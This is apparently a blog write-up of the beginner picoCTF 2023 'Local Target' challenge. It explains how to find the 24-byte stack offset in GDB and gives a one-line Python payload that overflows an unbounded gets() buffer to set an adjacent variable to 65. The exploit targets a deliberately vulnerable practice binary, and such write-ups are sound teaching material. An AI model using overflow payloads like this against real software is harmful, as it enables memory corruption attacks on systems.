---
title: "picoCTF 2023 — Local Target"
description: "Stack layout walkthrough for picoCTF 2023 Local Target: calculating exact byte distance between a local char buffer and an adjacent int variable in GDB."
pubDate: "2026-10-17"
slug: "picoctf-2023-local-target"
category: "Pwn"
series: "picoctf"
seriesOrder: 56
difficulty: "Beginner"
tags: ["picoctf", "pwn", "buffer-overflow", "gdb", "x86-64"]
officialUrl: "https://play.picoctf.org/"
comments: true
readingTime: 3
---

# picoCTF 2023 — Local Target

Halloo **SuiiKawaii** dessu!! Just like OverTheWire Narnia 0, **picoCTF 2023 — Local Target** is a super clean exercise in reading 64-bit stack offsets!

![Suisei](/assets/images/picoctf/suisei-2.gif)

## Task

Audit `local-target.c`: overwrite the local stack variable `num` from `64` (`0x40`) to **`65` (`0x41` = ASCII `'A'`)** via an unbounded `gets(input)` into `char input[16]`.

---

## A little bit of Theory

- On 64-bit x86-64, compiler stack alignment pads between `input[16]` and `int num` — inspect `disas main` in GDB to get the exact byte difference (here `24` bytes: `0x20 - 0x08 = 0x18`)!
- Because `65 == 0x41 == 'A'`, writing 24 padding bytes + `'A'` sets `num = 65` cleanly (since `gets` appends a null byte `\x00` right after!).

---

## Solution

```bash
# Verify stack offsets in GDB:
gdb -q ./local-target -ex "disas main" -ex quit
# 24 bytes padding + ASCII 'A' (0x41 = 65)
python3 -c 'print("B" * 24 + "A")' | ./local-target
```

---

## Troubleshooting & Defense

- Never guess stack padding — always check `[rbp - offset]` in GDB because compiler alignment varies across GCC versions.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
